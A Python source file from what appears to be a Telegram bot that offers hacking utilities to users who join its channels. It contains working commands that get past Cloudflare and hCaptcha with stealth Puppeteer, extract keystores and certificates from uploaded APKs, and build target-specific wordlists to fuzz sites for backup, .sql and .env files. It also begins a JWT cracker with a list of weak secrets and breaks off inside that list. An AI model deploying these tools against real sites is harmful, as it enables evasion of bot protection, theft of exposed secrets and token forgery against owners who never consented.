#!/usr/bin/env python3
# Auto-split from aicmd.py (Website Downloader Bot v17.0)
# ══════════════════════════════════════════════════
# 📢  FEATURE 8 — Force Join Channel (Must-Sub)
# ══════════════════════════════════════════════════
# DB structure: db["settings"]["force_channels"] = ["@channelusername", ...]
# Admin IDs always bypass — no check needed.

async def _get_force_channels(db: dict) -> list:
    return db.get("settings", {}).get("force_channels", [])

async def check_force_join(update: Update, context) -> bool:
    """
    Returns True if user is allowed to proceed.
    Admin always passes. Regular users must be member of all force channels.
    """
    uid = update.effective_user.id
    if uid in ADMIN_IDS:
        return True  # Admin — always free

    async with db_lock:
        db = _load_db_sync()
    channels = await _get_force_channels(db)
    if not channels:
        return True  # No force join configured — allow all

    not_joined = []
    for ch in channels:
        try:
            member = await context.bot.get_chat_member(chat_id=ch, user_id=uid)
            if member.status in ("left", "kicked", "banned"):
                not_joined.append(ch)
        except Exception:
            not_joined.append(ch)

    if not not_joined:
        return True

    # Build join buttons
    kb = []
    for ch in not_joined:
        label = ch if ch.startswith('@') else f"Channel"
        invite_link = ch if ch.startswith('@') else ch
        kb.append([InlineKeyboardButton(f"📢 {label} ကို Join လုပ်ပါ", url=f"https://t.me/{invite_link.lstrip('@')}")])
    kb.append([InlineKeyboardButton("✅ Join ပြီး — စစ်ဆေးပါ", callback_data="fj_check")])

    await update.effective_message.reply_text(
        "🔒 *Bot ကို သုံးရန် Channel Join လုပ်ရပါမည်*\n\n"
        "အောက်ပါ Channel(s) ကို Join ပြီးမှ ဆက်လုပ်ပါ:\n\n"
        + "\n".join(f"  • {ch}" for ch in not_joined),
        reply_markup=InlineKeyboardMarkup(kb),
        parse_mode='Markdown'
    )
    return False


async def force_join_callback(update: Update, context) -> None:
    """Callback for '✅ Join ပြီး — စစ်ဆေးပါ' button"""
    query = update.callback_query
    await query.answer()
    uid = query.from_user.id

    async with db_lock:
        db = _load_db_sync()
    channels = await _get_force_channels(db)

    not_joined = []
    for ch in channels:
        try:
            member = await context.bot.get_chat_member(chat_id=ch, user_id=uid)
            if member.status in ("left", "kicked", "banned"):
                not_joined.append(ch)
        except Exception:
            not_joined.append(ch)

    if not not_joined:
        try:
            await query.edit_message_text(
                "✅ *စစ်ဆေးမှု အောင်မြင်ပါပြီ!*\n\n"
                "Bot ကို အခုသုံးလို့ ရပါပြီ 🎉\n"
                "/start ကို နှိပ်ပါ",
                parse_mode='Markdown'
            )
        except BadRequest:
            pass  # Message already same content — ignore
    else:
        kb = []
        for ch in not_joined:
            kb.append([InlineKeyboardButton(
                f"📢 {ch} ကို Join လုပ်ပါ",
                url=f"https://t.me/{ch.lstrip('@')}"
            )])
        kb.append([InlineKeyboardButton("✅ Join ပြီး — စစ်ဆေးပါ", callback_data="fj_check")])
        new_text = (
            "❌ *မပြည့်စုံသေးပါ*\n\n"
            "အောက်ပါ channel(s) ကို မဖြစ်မနေ Join ပါ:\n\n"
            + "\n".join(f"  • {ch}" for ch in not_joined)
        )
        try:
            await query.edit_message_text(
                new_text,
                reply_markup=InlineKeyboardMarkup(kb),
                parse_mode='Markdown'
            )
        except BadRequest:
            # Message not modified (same channels) — just answer silently
            await query.answer("မပြည့်စုံသေးပါ — Channel Join ပြီးမှ ထပ်နှိပ်ပါ", show_alert=True)


async def appassets_cat_callback(update: Update, context) -> None:
    """Callback for /appassets category selection buttons."""
    query = update.callback_query
    await query.answer()
    uid = query.from_user.id
    data = query.data  # apa_images / apa_all / etc.

    cat = data[4:]  # strip "apa_"
    valid_cats = set(_ASSET_CATEGORIES.keys())

    if cat == "all":
        wanted_cats = valid_cats.copy()
    elif cat in valid_cats:
        wanted_cats = {cat}
    else:
        await query.edit_message_text("❌ Unknown category")
        return

    async with db_lock:
        db = _load_db_sync()
    u = get_user(db, uid)
    last_app = u.get("last_uploaded_app")

    if not last_app or not os.path.exists(last_app):
        await query.edit_message_text(
            "⚠️ ဖိုင် မတွေ့တော့ပါ — APK/IPA/ZIP ကို ထပ် upload ပါ"
        )
        return

    await query.edit_message_text(
        f"📦 Extracting `{', '.join(sorted(wanted_cats))}` from `{os.path.basename(last_app)}`...\n⏳"
    )
    # Pass query.message as the "update" target for _do_appassets_extract
    await _do_appassets_extract(query, context, last_app, wanted_cats)


@admin_only
async def cmd_setforcejoin(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """/setforcejoin @channel1 @channel2 ... | /setforcejoin off"""
    if not context.args:
        async with db_lock:
            db = _load_db_sync()
        chs = await _get_force_channels(db)
        await update.effective_message.reply_text(
            "📢 *Force Join Settings*\n\n"
            f"လက်ရှိ channels: `{'None' if not chs else ', '.join(chs)}`\n\n"
            "Usage:\n"
            "`/setforcejoin @mychannel` — Channel တစ်ခု set\n"
            "`/setforcejoin @ch1 @ch2` — Channel နှစ်ခု\n"
            "`/setforcejoin off` — ပိတ်မည်\n\n"
            "⚠️ Bot ကို Channel admin ထဲ ထည့်ထားဖို့ မမေ့ပါနဲ့",
            parse_mode='Markdown'
        )
        return

    async with db_lock:
        db = _load_db_sync()
        if context.args[0].lower() == "off":
            db["settings"]["force_channels"] = []
            _save_db_sync(db)
            await update.effective_message.reply_text("✅ Force Join ပိတ်လိုက်ပါပြီ")
            return
        channels = [a if a.startswith('@') else '@' + a for a in context.args]
        db["settings"]["force_channels"] = channels
        _save_db_sync(db)

    await update.effective_message.reply_text(
        f"✅ *Force Join set လုပ်ပြီး*\n\n"
        f"Channels: {', '.join(f'`{c}`' for c in channels)}\n\n"
        "Users တွေ join မလုပ်ရင် Bot သုံးခွင့် မရတော့ပါ\n"
        "⚠️ Bot ကို အဆိုပါ channel(s) မှာ admin အဖြစ် ထည့်ထားဖို့ မမေ့နဲ့",
        parse_mode='Markdown'
    )


# ══════════════════════════════════════════════════
# 📦  FEATURE 9 — Advanced APK Asset Extractor (/appassets)
# ══════════════════════════════════════════════════

_ASSET_CATEGORIES = {
    "images":   {'.png','.jpg','.jpeg','.gif','.webp','.svg','.bmp','.ico','.avif'},
    "audio":    {'.mp3','.wav','.ogg','.aac','.flac','.m4a','.opus'},
    "video":    {'.mp4','.webm','.mkv','.avi','.mov','.m4v','.3gp'},
    "layouts":  {'.xml'},
    "dex":      {'.dex'},
    "so_libs":  {'.so'},
    "fonts":    {'.ttf','.otf','.woff','.woff2'},
    "certs":    {'.pem','.cer','.crt','.p12','.pfx','.keystore','.jks'},
    "configs":  {'.json','.yaml','.yml','.properties','.cfg','.conf','.ini'},
    "scripts":  {'.js','.py','.sh','.rb','.php'},
    "docs":     {'.pdf','.txt','.md','.html','.htm'},
    "archives": {'.zip','.tar','.gz','.rar','.7z'},
}

def _categorize_asset(filename: str) -> str:
    ext = os.path.splitext(filename.lower())[1]
    for cat, exts in _ASSET_CATEGORIES.items():
        if ext in exts:
            return cat
    return "other"

def _extract_apk_assets_sync(filepath: str, wanted_cats: set, progress_cb=None) -> dict:
    """Extract assets from APK/IPA/ZIP by category."""
    result = {"files": {}, "stats": {}, "errors": []}

    if not zipfile.is_zipfile(filepath):
        result["errors"].append("Not a valid ZIP/APK/IPA file")
        return result

    with zipfile.ZipFile(filepath, 'r') as zf:
        names = zf.namelist()
        total = len(names)
        categorized = {}
        for name in names:
            cat = _categorize_asset(name)
            if cat in wanted_cats:
                categorized.setdefault(cat, []).append(name)

        result["stats"]["total_files"] = total
        for cat, files in categorized.items():
            result["stats"][cat] = len(files)

        # Extract to BytesIO zip
        import io
        out_buf = io.BytesIO()
        extracted = 0
        MAX_EXTRACT = 200  # max files per export
        with zipfile.ZipFile(out_buf, 'w', zipfile.ZIP_DEFLATED) as out_zf:
            for cat in wanted_cats:
                files = categorized.get(cat, [])
                for i, fname in enumerate(files[:MAX_EXTRACT]):
                    try:
                        data = zf.read(fname)
                        # Flatten long paths
                        short_name = f"{cat}/{os.path.basename(fname)}"
                        out_zf.writestr(short_name, data)
                        extracted += 1
                        if progress_cb and extracted % 20 == 0:
                            progress_cb(f"📦 Extracting... `{extracted}` files")
                    except Exception as e:
                        result["errors"].append(f"{fname}: {e}")

        result["extracted"] = extracted
        result["zip_buffer"] = out_buf
    return result


async def cmd_appassets(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """/appassets — Extract specific asset types from uploaded APK/IPA/ZIP"""
    uid = update.effective_user.id

    # Force join check
    if not await check_force_join(update, context):
        return

    allowed, wait = check_rate_limit(uid)
    if not allowed:
        await update.effective_message.reply_text(f"⏳ `{wait}s` စောင့်ပါ", parse_mode='Markdown')
        return

    # Check if user has a recently uploaded file
    async with db_lock:
        db = _load_db_sync()
    u = get_user(db, uid)
    last_app = u.get("last_uploaded_app")

    if not last_app or not os.path.exists(last_app):
        await update.effective_message.reply_text(
            "📦 *APK Asset Extractor*\n\n"
            "APK / IPA / ZIP / JAR ဖိုင်ကို ဦးစွာ Chat ထဲ Upload လုပ်ပါ\n"
            "Upload ပြီးရင် `/appassets` ကို ရိုက်ပြီး Category ရွေးပါ\n\n"
            "Extract လုပ်နိုင်သော Category များ:\n"
            "🖼 `images` — PNG, JPG, SVG, WebP\n"
            "🎵 `audio` — MP3, WAV, OGG, AAC\n"
            "🎬 `video` — MP4, WebM, MKV\n"
            "📐 `layouts` — XML Layout files\n"
            "⚙️ `dex` — classes.dex (bytecode)\n"
            "🔧 `so_libs` — .so Native libraries\n"
            "🔤 `fonts` — TTF, OTF, WOFF\n"
            "🔒 `certs` — PEM, CER, Keystores\n"
            "📋 `configs` — JSON, YAML, Properties\n"
            "📝 `scripts` — JS, Python, Shell\n"
            "📄 `docs` — PDF, TXT, HTML\n"
            "🗜 `archives` — ZIP, TAR, GZ",
            parse_mode='Markdown'
        )
        return

    # Parse category args
    valid_cats = set(_ASSET_CATEGORIES.keys())
    wanted_cats = set()
    if context.args:
        for a in context.args:
            a = a.lower().strip()
            if a == "all":
                wanted_cats = valid_cats.copy()
                break
            if a in valid_cats:
                wanted_cats.add(a)

    if not wanted_cats:
        # Build selection keyboard
        rows = []
        cats_list = list(valid_cats)
        for i in range(0, len(cats_list), 3):
            row = [InlineKeyboardButton(c, callback_data=f"apa_{c}") for c in cats_list[i:i+3]]
            rows.append(row)
        rows.append([InlineKeyboardButton("📦 ALL Categories", callback_data="apa_all")])
        await update.effective_message.reply_text(
            "📦 *Extract လုပ်မည့် Category ရွေးပါ:*\n\n"
            "_(သို့မဟုတ်)_ `/appassets images audio layouts` ဟု ရိုက်နိုင်သည်",
            reply_markup=InlineKeyboardMarkup(rows),
            parse_mode='Markdown'
        )
        return

    await _do_appassets_extract(update, context, last_app, wanted_cats)


async def _do_appassets_extract(update, context, filepath: str, wanted_cats: set):
    import io
    fname = os.path.basename(filepath)
    msg = await update.effective_message.reply_text(
        f"📦 *Asset Extractor — `{fname}`*\n\n"
        f"Categories: `{', '.join(sorted(wanted_cats))}`\n"
        "⏳ Extracting...",
        parse_mode='Markdown'
    )
    progress_q = []

    async def _prog():
        while True:
            await asyncio.sleep(2)
            if progress_q:
                txt = progress_q[-1]; progress_q.clear()
                try:
                    await msg.edit_text(
                        f"📦 *Extracting `{fname}`*\n\n{txt}", parse_mode='Markdown')
                except Exception:
                    pass

    prog = asyncio.create_task(_prog())
    try:
        result = await asyncio.to_thread(
            _extract_apk_assets_sync, filepath, wanted_cats,
            lambda t: progress_q.append(t)
        )
    except Exception as e:
        prog.cancel()
        await msg.edit_text(f"❌ Error: `{e}`", parse_mode='Markdown')
        return
    finally:
        prog.cancel()

    if result.get("errors") and result.get("extracted", 0) == 0:
        await msg.edit_text(f"❌ `{'\\n'.join(result['errors'][:3])}`", parse_mode='Markdown')
        return

    stats = result["stats"]
    extracted = result.get("extracted", 0)
    zip_buf: io.BytesIO = result.get("zip_buffer")

    if extracted == 0:
        stat_lines = "\n".join(f"  {cat}: `0`" for cat in sorted(wanted_cats))
        await msg.edit_text(
            f"📭 *No files found*\n\nCategory တွေမှာ ဖိုင် မတွေ့ပါ:\n{stat_lines}",
            parse_mode='Markdown'
        )
        return

    stat_lines = "\n".join(
        f"  {cat}: `{stats.get(cat, 0)}`" for cat in sorted(wanted_cats)
    )
    zip_buf.seek(0)
    zip_size_mb = zip_buf.getbuffer().nbytes / 1024 / 1024

    await msg.edit_text(
        f"✅ *Extraction ပြီးပါပြီ*\n\n"
        f"📦 Extracted: `{extracted}` files\n"
        f"💾 Size: `{zip_size_mb:.2f}` MB\n\n"
        f"*Per Category:*\n{stat_lines}\n\n"
        "📤 ZIP upload နေပါသည်...",
        parse_mode='Markdown'
    )

    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    safe_fname = re.sub(r'[^\w\-]', '_', os.path.splitext(os.path.basename(filepath))[0])
    zip_name = f"assets_{safe_fname}_{ts}.zip"

    try:
        await context.bot.send_document(
            chat_id=update.effective_chat.id,
            document=zip_buf,
            filename=zip_name,
            caption=(
                f"📦 *APK Assets — `{os.path.basename(filepath)}`*\n"
                f"📂 `{extracted}` files extracted\n"
                f"💾 `{zip_size_mb:.2f}` MB\n"
                f"Categories: `{', '.join(sorted(wanted_cats))}`"
            ),
            parse_mode='Markdown'
        )
    except Exception as e:
        await update.effective_message.reply_text(f"❌ Upload error: `{e}`", parse_mode='Markdown')


# ══════════════════════════════════════════════════
# 🤖  FEATURE 10 — Anti-Bot & Captcha Bypass (/antibot)
# ══════════════════════════════════════════════════

async def cmd_antibot(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """/antibot <url> — Cloudflare/hCaptcha bypass via human-like Puppeteer"""
    if not await check_force_join(update, context):
        return

    if not context.args:
        await update.effective_message.reply_text(
            "📌 *Usage:* `/antibot https://example.com`\n\n"
            "🤖 *Bypass Methods:*\n"
            "  ① Human-like mouse movement + delay simulation\n"
            "  ② Random viewport + timezone spoofing\n"
            "  ③ Canvas/WebGL fingerprint randomization\n"
            "  ④ Stealth Puppeteer (navigator.webdriver=false)\n"
            "  ⑤ Cloudflare Turnstile passive challenge wait\n"
            "  ⑥ hCaptcha detection + fallback screenshot\n\n"
            "⚙️ *Requirements:*\n"
            "  `node js_antibot.js` script + puppeteer-extra-plugin-stealth\n\n"
            "⚠️ _Authorized testing only_",
            parse_mode='Markdown'
        )
        return

    uid = update.effective_user.id
    allowed, wait = check_rate_limit(uid)
    if not allowed:
        await update.effective_message.reply_text(f"⏳ `{wait}s` စောင့်ပါ", parse_mode='Markdown')
        return

    url = context.args[0].strip()
    if not url.startswith('http'):
        url = 'https://' + url

    safe_ok, reason = is_safe_url(url)
    if not safe_ok:
        await update.effective_message.reply_text(f"🚫 `{reason}`", parse_mode='Markdown')
        return

    if not PUPPETEER_OK:
        await update.effective_message.reply_text(
            "❌ *Puppeteer မရှိသေးပါ*\n\n"
            "Setup:\n"
            "```\nnpm install puppeteer puppeteer-extra puppeteer-extra-plugin-stealth\n```",
            parse_mode='Markdown'
        )
        return

    domain = urlparse(url).netloc
    msg = await update.effective_message.reply_text(
        f"🤖 *Anti-Bot Bypass — `{domain}`*\n\n"
        "① Stealth mode on\n"
        "② Human-like behavior injecting...\n"
        "③ Waiting for challenge...\n⏳",
        parse_mode='Markdown'
    )

    antibot_script = os.path.join(os.path.dirname(os.path.abspath(__file__)), "js_antibot.js")

    def _run_antibot():
        if not os.path.exists(antibot_script):
            # Inline fallback — use existing js_render with stealth hint
            return _run_antibot_fallback(url)
        try:
            result = subprocess.run(
                ["node", antibot_script, url],
                capture_output=True, timeout=90, text=True, shell=False
            )
            if result.returncode == 0 and result.stdout.strip():
                return {"success": True, "html": result.stdout, "method": "stealth_puppeteer"}
            return {"success": False, "error": result.stderr[:200] or "Empty response"}
        except subprocess.TimeoutExpired:
            return {"success": False, "error": "Timeout (90s) — challenge too complex"}
        except Exception as e:
            return {"success": False, "error": str(e)}

    def _run_antibot_fallback(url: str) -> dict:
        """Fallback — try puppeteer with delay headers if no antibot script"""
        if not PUPPETEER_OK:
            return {"success": False, "error": "Puppeteer not available"}
        try:
            result = subprocess.run(
                ["node", JS_RENDER, url],
                capture_output=True, timeout=60, text=True, shell=False
            )
            if result.returncode == 0 and result.stdout.strip():
                return {"success": True, "html": result.stdout, "method": "js_render_fallback"}
            return {"success": False, "error": "JS render failed"}
        except Exception as e:
            return {"success": False, "error": str(e)}

    try:
        res = await asyncio.to_thread(_run_antibot)
    except Exception as e:
        await msg.edit_text(f"❌ Error: `{e}`", parse_mode='Markdown')
        return

    if not res["success"]:
        await msg.edit_text(
            f"❌ *Bypass မအောင်မြင်ဘူး*\n\n"
            f"Error: `{res['error']}`\n\n"
            "_Challenge level မြင့်လွန်းနိုင်သည် သို့မဟုတ် manual CAPTCHA solve လိုနိုင်ပါသည်_",
            parse_mode='Markdown'
        )
        return

    html = res["html"]
    method = res.get("method", "unknown")
    html_size_kb = len(html.encode()) / 1024

    # Save and send as file
    import io
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    safe_d = re.sub(r'[^\w\-]', '_', domain)
    html_buf = io.BytesIO(html.encode('utf-8', errors='replace'))

    await msg.edit_text(
        f"✅ *Bypass အောင်မြင်ပါပြီ!*\n\n"
        f"🌐 `{domain}`\n"
        f"⚙️ Method: `{method}`\n"
        f"📄 HTML Size: `{html_size_kb:.1f}` KB\n\n"
        "📤 HTML file upload နေပါသည်...",
        parse_mode='Markdown'
    )

    try:
        await context.bot.send_document(
            chat_id=update.effective_chat.id,
            document=html_buf,
            filename=f"antibot_{safe_d}_{ts}.html",
            caption=(
                f"🤖 *Anti-Bot Bypass — `{domain}`*\n"
                f"Method: `{method}`\n"
                f"Size: `{html_size_kb:.1f}` KB"
            ),
            parse_mode='Markdown'
        )
    except Exception as e:
        await update.effective_message.reply_text(f"❌ Upload: `{e}`", parse_mode='Markdown')


# ══════════════════════════════════════════════════
# 🗂️  FEATURE 11 — Smart Context-Aware Fuzzer (/smartfuzz)
#     CeWL-style wordlist generator + fuzzer
# ══════════════════════════════════════════════════

_SMARTFUZZ_STOP_WORDS = {
    'the','a','an','in','on','at','for','of','to','is','are','was','were',
    'and','or','but','if','with','this','that','from','by','not','it',
    'be','as','we','you','he','she','they','have','has','had','do','does',
    'did','will','would','could','should','may','might','can','our','your',
    'their','its','which','who','what','how','when','where','why',
}

def _build_context_wordlist(url: str, progress_cb=None) -> tuple:
    """
    CeWL-style: scrape target, extract unique words → generate permutations.
    Returns (wordlist: list, raw_words: list)
    """
    parsed = urlparse(url)
    root   = f"{parsed.scheme}://{parsed.netloc}"
    domain_parts = parsed.netloc.replace('www.', '').split('.')

    all_words = set()

    # ── Scrape homepage + up to 3 internal pages ──
    try:
        r = requests.get(url, headers=_get_headers(), timeout=12, verify=False)
        soup = BeautifulSoup(r.text, 'html.parser')
        if progress_cb:
            progress_cb("🌐 Homepage scraped")

        # Extract text words
        for tag in soup.find_all(['h1','h2','h3','h4','title','p','li','span','a','button','label']):
            text = tag.get_text(separator=' ')
            for w in re.findall(r'[a-zA-Z0-9_\-]{3,20}', text):
                all_words.add(w.lower())

        # Extract from meta tags
        for meta in soup.find_all('meta'):
            content = meta.get('content', '') + ' ' + meta.get('name', '')
            for w in re.findall(r'[a-zA-Z0-9_\-]{3,20}', content):
                all_words.add(w.lower())

        # Extract from JS variables / identifiers
        for script in soup.find_all('script'):
            src_text = script.string or ''
            for w in re.findall(r'(?:var|let|const|function)\s+([a-zA-Z_][a-zA-Z0-9_]{2,20})', src_text):
                all_words.add(w.lower())

        # Extract from class names and IDs
        for tag in soup.find_all(True):
            for attr in ('class', 'id', 'name'):
                vals = tag.get(attr, [])
                if isinstance(vals, str):
                    vals = [vals]
                for v in vals:
                    for w in re.split(r'[-_\s]', v):
                        if 3 <= len(w) <= 20:
                            all_words.add(w.lower())

        # Crawl 3 more internal pages
        links = list(get_internal_links(r.text, url))[:3]
        for link in links:
            try:
                r2 = requests.get(link, headers=_get_headers(), timeout=8, verify=False)
                soup2 = BeautifulSoup(r2.text, 'html.parser')
                for tag in soup2.find_all(['h1','h2','h3','title','p']):
                    for w in re.findall(r'[a-zA-Z0-9_\-]{3,20}', tag.get_text()):
                        all_words.add(w.lower())
            except Exception:
                pass

    except Exception as e:
        if progress_cb:
            progress_cb(f"⚠️ Scrape error: {e}")

    # Add domain parts
    for part in domain_parts:
        all_words.add(part.lower())

    # Filter stop words + numeric-only
    raw_words = sorted(
        w for w in all_words
        if w not in _SMARTFUZZ_STOP_WORDS and not w.isdigit() and len(w) >= 3
    )

    if progress_cb:
        progress_cb(f"📝 Raw words: `{len(raw_words)}`")

    # ── Generate permutations ──────────────────────
    current_year = datetime.now().year
    years        = [str(y) for y in range(current_year - 3, current_year + 2)]
    suffixes      = ['', '_backup', '_old', '_bak', '.bak', '_2025', '_2024',
                     '_dev', '_test', '_staging', '_prod', '_new', '_v2',
                     '.zip', '.sql', '.tar.gz', '.env', '.json']
    prefixes      = ['', 'backup_', 'old_', 'dev_', 'test_', 'admin_', 'api_',
                     '.', '_']

    wordlist = set()

    # Base words
    for w in raw_words[:80]:   # top 80 words
        wordlist.add(w)
        wordlist.add(w + '.php')
        wordlist.add(w + '.html')
        wordlist.add(w + '.txt')
        # Year combos
        for yr in years[:3]:
            wordlist.add(f"{w}_{yr}")
            wordlist.add(f"{w}_{yr}.zip")
            wordlist.add(f"{w}_{yr}.sql")
        # Suffix combos
        for suf in suffixes[:8]:
            wordlist.add(w + suf)
        # Prefix combos
        for pfx in prefixes[:5]:
            if pfx:
                wordlist.add(pfx + w)

    # Domain-specific combos
    for part in domain_parts[:3]:
        for yr in years:
            wordlist.add(f"{part}_{yr}")
            wordlist.add(f"{part}_{yr}.zip")
            wordlist.add(f"{part}_backup_{yr}")
            wordlist.add(f"backup_{part}")
            wordlist.add(f"{part}_db.sql")
            wordlist.add(f"{part}.sql")

    final_wordlist = sorted(wordlist)
    if progress_cb:
        progress_cb(f"🎯 Wordlist: `{len(final_wordlist)}` entries generated")

    return final_wordlist, raw_words


def _smartfuzz_probe_sync(base_url: str, wordlist: list, progress_cb=None) -> list:
    """Probe all wordlist entries against target."""
    found = []

    # Baseline fingerprint
    try:
        r404 = requests.get(
            base_url.rstrip('/') + '/xyznotfound_abc123_never_exists',
            timeout=6, verify=False, headers=_get_headers()
        )
        baseline_status = r404.status_code
        baseline_hash   = hashlib.md5(r404.content[:512]).hexdigest()
        baseline_size   = len(r404.content)
    except Exception:
        baseline_status, baseline_hash, baseline_size = 404, '', 0

    def _probe(word):
        target = base_url.rstrip('/') + '/' + word.lstrip('/')
        try:
            r = requests.get(target, timeout=5, verify=False, headers=_get_headers(),
                             allow_redirects=True, stream=True)
            chunk = b''
            for part in r.iter_content(512):
                chunk += part
                if len(chunk) >= 512: break
            r.close()
            r_hash = hashlib.md5(chunk[:512]).hexdigest()
            r_size = len(chunk)
            # Filter baseline catch-all
            if r.status_code == baseline_status:
                if r_hash == baseline_hash: return None
                if baseline_size > 0 and abs(r_size - baseline_size) < 30: return None
            if r.status_code in (200, 201, 301, 302, 401, 403, 500):
                return {"url": target, "word": word, "status": r.status_code, "size": r_size}
        except Exception:
            pass
        return None

    done = 0
    with concurrent.futures.ThreadPoolExecutor(max_workers=15) as ex:
        fmap = {ex.submit(_probe, w): w for w in wordlist}
        for fut in concurrent.futures.as_completed(fmap, timeout=120):
            done += 1
            if progress_cb and done % 30 == 0:
                progress_cb(f"🧪 Fuzzing: `{done}/{len(wordlist)}` | Found: `{len(found)}`")
            try:
                res = fut.result(timeout=6)
                if res:
                    found.append(res)
            except Exception:
                pass

    found.sort(key=lambda x: (x['status'] != 200, x['status']))
    return found


async def cmd_smartfuzz(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """/smartfuzz <url> — Context-aware wordlist builder + fuzzer"""
    if not await check_force_join(update, context):
        return

    if not context.args:
        await update.effective_message.reply_text(
            "📌 *Usage:* `/smartfuzz https://example.com`\n\n"
            "🗂️ *Smart Fuzzer — 3 Phases:*\n\n"
            "① *Context Harvesting* — Target ကို scrape ပြီး\n"
            "   Company name, product name, developer identifiers,\n"
            "   JS variables, class/ID names, meta keywords\n"
            "   တွေကို ဆုပ်ကိုင်ပါမည်\n\n"
            "② *Wordlist Generation* (CeWL-style)\n"
            "   ရလာတဲ့ words တွေကို backup/year/suffix combos\n"
            "   နဲ့ permutate လုပ်ပြီး custom dictionary ဆောက်ပါမည်\n"
            "   Example: `companyname_backup_2025.zip`\n\n"
            "③ *Smart Fuzzing*\n"
            "   Custom wordlist ဖြင့် target ကို probe လုပ်ပြီး\n"
            "   Baseline fingerprinting ဖြင့် false-positive စစ်ပါမည်\n\n"
            "📦 Wordlist + Results ကို export ပေးမည်\n"
            "⚠️ _Authorized testing only_",
            parse_mode='Markdown'
        )
        return

    uid = update.effective_user.id
    allowed, wait = check_rate_limit(uid)
    if not allowed:
        await update.effective_message.reply_text(f"⏳ `{wait}s` စောင့်ပါ", parse_mode='Markdown')
        return

    url = context.args[0].strip()
    if not url.startswith('http'):
        url = 'https://' + url

    safe_ok, reason = is_safe_url(url)
    if not safe_ok:
        await update.effective_message.reply_text(f"🚫 `{reason}`", parse_mode='Markdown')
        return

    domain = urlparse(url).netloc
    base_url = f"{urlparse(url).scheme}://{urlparse(url).netloc}"
    msg = await update.effective_message.reply_text(
        f"🗂️ *Smart Fuzzer — `{domain}`*\n\n"
        "① Harvesting words from target...\n"
        "② Building custom wordlist...\n"
        "③ Fuzzing...\n\n⏳",
        parse_mode='Markdown'
    )

    progress_q = []

    async def _prog():
        while True:
            await asyncio.sleep(3)
            if progress_q:
                txt = progress_q[-1]; progress_q.clear()
                try:
                    await msg.edit_text(
                        f"🗂️ *SmartFuzz — `{domain}`*\n\n{txt}", parse_mode='Markdown')
                except Exception:
                    pass

    prog = asyncio.create_task(_prog())
    try:
        wordlist, raw_words = await asyncio.to_thread(
            _build_context_wordlist, url, lambda t: progress_q.append(t)
        )
        if not wordlist:
            prog.cancel()
            await msg.edit_text("❌ Words ဆွဲထုတ်မရပါ — site ကို access လုပ်မရနိုင်ပါ", parse_mode='Markdown')
            return

        progress_q.append(f"✅ Wordlist: `{len(wordlist)}` words\n🧪 Fuzzing နေပါသည်...")
        found = await asyncio.to_thread(
            _smartfuzz_probe_sync, base_url, wordlist,
            lambda t: progress_q.append(t)
        )
    except Exception as e:
        prog.cancel()
        await msg.edit_text(f"❌ Error: `{e}`", parse_mode='Markdown')
        return
    finally:
        prog.cancel()

    # ── Summary ───────────────────────────────────
    hits_200   = [f for f in found if f['status'] == 200]
    hits_auth  = [f for f in found if f['status'] in (401, 403)]
    hits_redir = [f for f in found if f['status'] in (301, 302)]
    hits_err   = [f for f in found if f['status'] == 500]

    lines = [
        f"🗂️ *SmartFuzz Results — `{domain}`*",
        f"━━━━━━━━━━━━━━━━━━━━",
        f"📝 Words scraped: `{len(raw_words)}`",
        f"🎯 Wordlist generated: `{len(wordlist)}`",
        f"🔍 Total probed: `{len(wordlist)}`",
        f"✅ Found: `{len(found)}` interesting",
        "",
    ]

    if hits_200:
        lines.append(f"*✅ HTTP 200 — Accessible ({len(hits_200)}):*")
        for h in hits_200[:15]:
            lines.append(f"  🟢 `/{h['word']}` → `{h['size']}B`")
        lines.append("")

    if hits_auth:
        lines.append(f"*🔒 Protected 401/403 ({len(hits_auth)}):*")
        for h in hits_auth[:10]:
            lines.append(f"  🔐 `/{h['word']}` [{h['status']}]")
        lines.append("")

    if hits_redir:
        lines.append(f"*↩️ Redirects ({len(hits_redir)}):*")
        for h in hits_redir[:5]:
            lines.append(f"  ↪ `/{h['word']}` [{h['status']}]")
        lines.append("")

    if hits_err:
        lines.append(f"*⚠️ Server Errors 500 ({len(hits_err)}):*")
        for h in hits_err[:5]:
            lines.append(f"  🔴 `/{h['word']}`")
        lines.append("")

    if not found:
        lines.append("📭 _Interesting paths မတွေ့ပါ_")

    lines.append("⚠️ _Authorized testing only_")

    report = "\n".join(lines)
    try:
        if len(report) <= 4000:
            await msg.edit_text(report, parse_mode='Markdown')
        else:
            await msg.edit_text(report[:4000], parse_mode='Markdown')
    except Exception:
        await update.effective_message.reply_text(report[:4000], parse_mode='Markdown')

    # ── Export wordlist + results as ZIP ─────────
    import io, zipfile as _zf
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    safe_d = re.sub(r'[^\w\-]', '_', domain)
    zip_buf = io.BytesIO()

    with _zf.ZipFile(zip_buf, 'w', _zf.ZIP_DEFLATED) as zf:
        zf.writestr("wordlist.txt", "\n".join(wordlist))
        zf.writestr("raw_words.txt", "\n".join(sorted(raw_words)))
        result_lines = [f"{f['status']}\t{f['url']}\t{f['size']}B" for f in found]
        zf.writestr("results.txt", "\n".join(result_lines) or "No results")
        zf.writestr("results.json", json.dumps({
            "domain": domain, "scanned_at": datetime.now().isoformat(),
            "wordlist_size": len(wordlist), "raw_words": len(raw_words),
            "found": found
        }, indent=2))

    zip_buf.seek(0)
    try:
        await context.bot.send_document(
            chat_id=update.effective_chat.id,
            document=zip_buf,
            filename=f"smartfuzz_{safe_d}_{ts}.zip",
            caption=(
                f"🗂️ *SmartFuzz Export — `{domain}`*\n"
                f"📝 Wordlist: `{len(wordlist)}` | Found: `{len(found)}`\n"
                "Files: `wordlist.txt` + `raw_words.txt` + `results.json`"
            ),
            parse_mode='Markdown'
        )
    except Exception as e:
        logger.warning("SmartFuzz export error: %s", e)


# ══════════════════════════════════════════════════
# 🎟️  FEATURE 12 — Advanced JWT Attacker & Cracker (/jwtattack)
# ══════════════════════════════════════════════════

import base64 as _b64

_JWT_COMMON_SECRETS = [
    "secret","password","123456","admin","key","jwt","token","test",
    "changeme","mysecret","your-256-bit-secret","your-secret-key",
    "secret_key","jwt_secret","app_secret","supersecret","private",
    "qwerty","abc123","letmein","welcome","monkey","dragon","master",
    "your-secret","secretkey","jwtpassword","pass","1234","12345",
